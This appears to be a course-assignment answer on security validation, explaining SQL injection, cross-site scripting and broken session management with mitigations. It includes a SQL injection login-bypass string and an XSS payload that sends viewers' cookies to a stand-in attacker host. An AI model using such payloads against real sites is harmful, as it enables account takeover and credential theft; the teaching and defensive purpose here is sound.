# Section C – Security-Oriented Validation and Structural Vulnerability Examination

## Q3. Security Validation

### Part 1: Role of Security Validation in Software Verification and Validation

Security validation is the process of confirming that a software system enforces its intended security controls and does not expose attack surfaces that could be exploited in production. It sits within the broader Verification and Validation (V&V) framework as a specialized discipline focused on confidentiality, integrity, and availability.

**Verification** answers the question: "Are we building the system right?" — i.e., does the code implement the security design correctly (e.g., is encryption applied as designed?).

**Validation** answers the question: "Are we building the right system?" — i.e., does the system actually resist real-world threats as stakeholders require?

Security validation serves several critical roles:

- **Threat surface reduction** — Identifies and eliminates attack vectors before deployment, reducing the probability of breach
- **Compliance assurance** — Provides documented evidence that the system meets regulatory requirements (OWASP Top 10, PCI-DSS, ISO 27001, HIPAA)
- **Risk quantification** — Classifies vulnerabilities by severity (Critical, High, Medium, Low) allowing informed remediation prioritization
- **Defense-in-depth confirmation** — Validates that multiple layers of security controls work as intended, not just the outermost layer
- **Evidence generation** — Produces auditable artifacts (scan reports, logs, findings tables) that demonstrate due diligence to regulators and stakeholders

Without security validation, software may pass all functional tests yet remain exploitable. It is a non-negotiable step before any production deployment of systems handling sensitive data.

---

### Part 2: Three Common Structural Vulnerabilities in Web Applications

#### 1. SQL Injection (SQLi)

**What it is:**
SQL injection occurs when user-supplied input is embedded directly into database query strings without proper sanitization or parameterization. An attacker can inject malicious SQL syntax to manipulate the query logic.

**Example:**
```
Input: admin' OR '1'='1
Query: SELECT * FROM users WHERE username = 'admin' OR '1'='1'
Result: Authentication bypassed — returns all users
```

**Impact:**
- Unauthorized data access or exfiltration
- Data deletion or modification
- Full database server compromise in severe cases
- Authentication bypass

**Mitigation:**
- Use parameterized queries / prepared statements exclusively
- Apply input validation and allowlisting
- Use ORM frameworks with built-in protections
- Apply least-privilege database accounts

---

#### 2. Cross-Site Scripting (XSS)

**What it is:**
XSS vulnerabilities allow attackers to inject malicious client-side scripts (typically JavaScript) into web pages that are then executed in the browsers of other users. This occurs when user input is reflected or stored in the DOM without proper output encoding.

**Types:**
- **Reflected XSS** — Script delivered via a crafted URL, executes immediately
- **Stored XSS** — Script persisted in the database, executes for every user who views the content
- **DOM-based XSS** — Script manipulates the DOM client-side without server involvement

**Example:**
```
Input: <script>document.location='https://attacker.com/steal?c='+document.cookie</script>
Result: All viewers' session cookies sent to attacker
```

**Impact:**
- Session hijacking and account takeover
- Credential theft
- Defacement of application pages
- Malware distribution to users

**Mitigation:**
- Encode all output before rendering in HTML context
- Implement Content Security Policy (CSP) headers
- Use frameworks with auto-escaping (React, Angular)
- Validate and sanitize all user input server-side

---

#### 3. Broken Authentication and Session Management

**What it is:**
This vulnerability class covers weaknesses in how applications implement authentication mechanisms and manage session tokens. Flaws may include weak credentials policies, insecure session token generation, missing session expiration, or improper session invalidation.

**Common manifestations:**
- Session tokens with low entropy (predictable/guessable)
- Session tokens transmitted over HTTP (not HTTPS)
- No server-side session invalidation on logout
- No timeout for inactive sessions
- Credentials stored in plaintext or with weak hashing (MD5, SHA1)

**Example:**
An attacker captures a session token from network traffic (if not HTTPS), replays it after the user logs out, and gains unauthorized access because the server never invalidated the token.

**Impact:**
- Account takeover without knowing credentials
- Identity impersonation
- Privilege escalation
- Full compromise of user data

**Mitigation:**
- Enforce HTTPS for all authenticated traffic
- Use cryptographically secure, high-entropy session tokens
- Invalidate tokens server-side on logout and timeout
- Enforce session timeout policies
- Hash passwords with bcrypt, scrypt, or Argon2
